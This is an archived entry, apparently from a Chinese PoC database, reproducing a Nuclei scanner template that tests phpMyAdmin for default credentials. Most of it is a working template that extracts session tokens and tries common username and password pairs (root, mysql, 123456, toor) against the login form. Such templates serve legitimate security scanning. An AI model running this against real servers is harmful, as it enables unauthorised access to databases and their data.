---
title: 'phpmyadmin-default-login: phpMyAdmin - Default Login'
cve: ''
severity: 高危
type: ''
vendor: phpmyadmin
product: phpMyAdmin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/phpmyadmin/phpmyadmin-default-login.yaml
biupoc_url: https://poc.biu.life/ti/TEZzo0IoxKV4cl8XK4oFfWaA0j6YLXcd2N44TVhRcEUjENlsV7qoWrM-d_sAfcT_HEX_DJiFC9owy9pFp5GpVcfp9g
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/phpmyadmin/phpmyadmin-default-login.yaml
- https://stackoverflow.com/questions/5818358/phpmyadmin-default-login-password
- https://dba.stackexchange.com/questions/232318/default-phpmyadmin-login-credentials
- https://superuser.com/questions/697145/how-to-set-login-to-phpmyadmin-for-default-user-password-in-wamp-server
- https://docs.bitnami.com/aws/infrastructure/nginx/get-started/access-phpmyadmin/
- https://www.tecmint.com/change-secure-phpmyadmin-login-url-page/
- https://codeless.co/phpmyadmin-default-password/
- https://docs.phpmyadmin.net/en/latest/config.html
- https://www.geeksforgeeks.org/php/how-to-find-the-username-and-password-in-phpmyadmin-in-windows/
- https://github.com/projectdiscovery/nuclei-templates/issues/8417
---

# phpmyadmin-default-login: phpMyAdmin - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TEZzo0IoxKV4cl8XK4oFfWaA0j6YLXcd2N44TVhRcEUjENlsV7qoWrM-d_sAfcT_HEX_DJiFC9owy9pFp5GpVcfp9g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：phpMyAdmin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

phpMyAdmin contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.shodan: http.title:phpMyAdmin

## PoC

```yaml
id: phpmyadmin-default-login

info:
  name: phpMyAdmin - Default Login
  author: Natto97,notwhy
  severity: high
  description: phpMyAdmin contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://www.phpmyadmin.net
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:phpmyadmin:phpmyadmin:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 16
    shodan-query: http.title:phpMyAdmin
    product: phpmyadmin
    vendor: phpmyadmin
  tags: default-login,phpmyadmin,vuln

http:
  - raw:
      - |
        GET /index.php HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /index.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: phpMyAdmin={{token2}}; pma_lang=en

        set_session={{session}}&pma_username={{user}}&pma_password={{password}}&server=1&route=%2F&token={{token}}

    attack: clusterbomb
    payloads:
      user:
        - root
        - mysql
      password:
        - 123456
        - root
        - mysql
        - toor

    extractors:
      - type: regex
        name: token
        internal: true
        group: 1
        regex:
          - 'name="token" value="([0-9a-z]+)"'

      - type: regex
        name: token2
        internal: true
        group: 1
        regex:
          - 'name="set_session" value="([0-9a-z]+)"'

      - type: regex
        name: session
        part: header
        internal: true
        group: 2
        regex:
          - "phpMyAdmin(_https)?=([0-9a-z]+)" # for HTTPS
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - contains(header_2, "phpMyAdmin=") && contains(header_2, "pmaUser-1=")
          - status_code_2 == 302
          - contains(header_2, 'index.php?collation_connection=utf8mb4_unicode_ci') || contains(header_2, '/index.php?route=/&route=%2F')
        condition: and
# digest: 490a004630440220388939553edc8b1f582eb81852647f5779e965113054b3921e891418ff1aa48c02207c128512e716ebc9119c0350fa294b8847933ce628a2a601a66fa965db32369a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_phpmyadmin-default-login-phpmyadmin-default-login.yaml`](../../pocs/2025/2025_phpmyadmin-default-login-phpmyadmin-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/phpmyadmin/phpmyadmin-default-login.yaml
- https://stackoverflow.com/questions/5818358/phpmyadmin-default-login-password
- https://dba.stackexchange.com/questions/232318/default-phpmyadmin-login-credentials
- https://superuser.com/questions/697145/how-to-set-login-to-phpmyadmin-for-default-user-password-in-wamp-server
- https://docs.bitnami.com/aws/infrastructure/nginx/get-started/access-phpmyadmin/
- https://www.tecmint.com/change-secure-phpmyadmin-login-url-page/
- https://codeless.co/phpmyadmin-default-password/
- https://docs.phpmyadmin.net/en/latest/config.html
- https://www.geeksforgeeks.org/php/how-to-find-the-username-and-password-in-phpmyadmin-in-windows/
- https://github.com/projectdiscovery/nuclei-templates/issues/8417
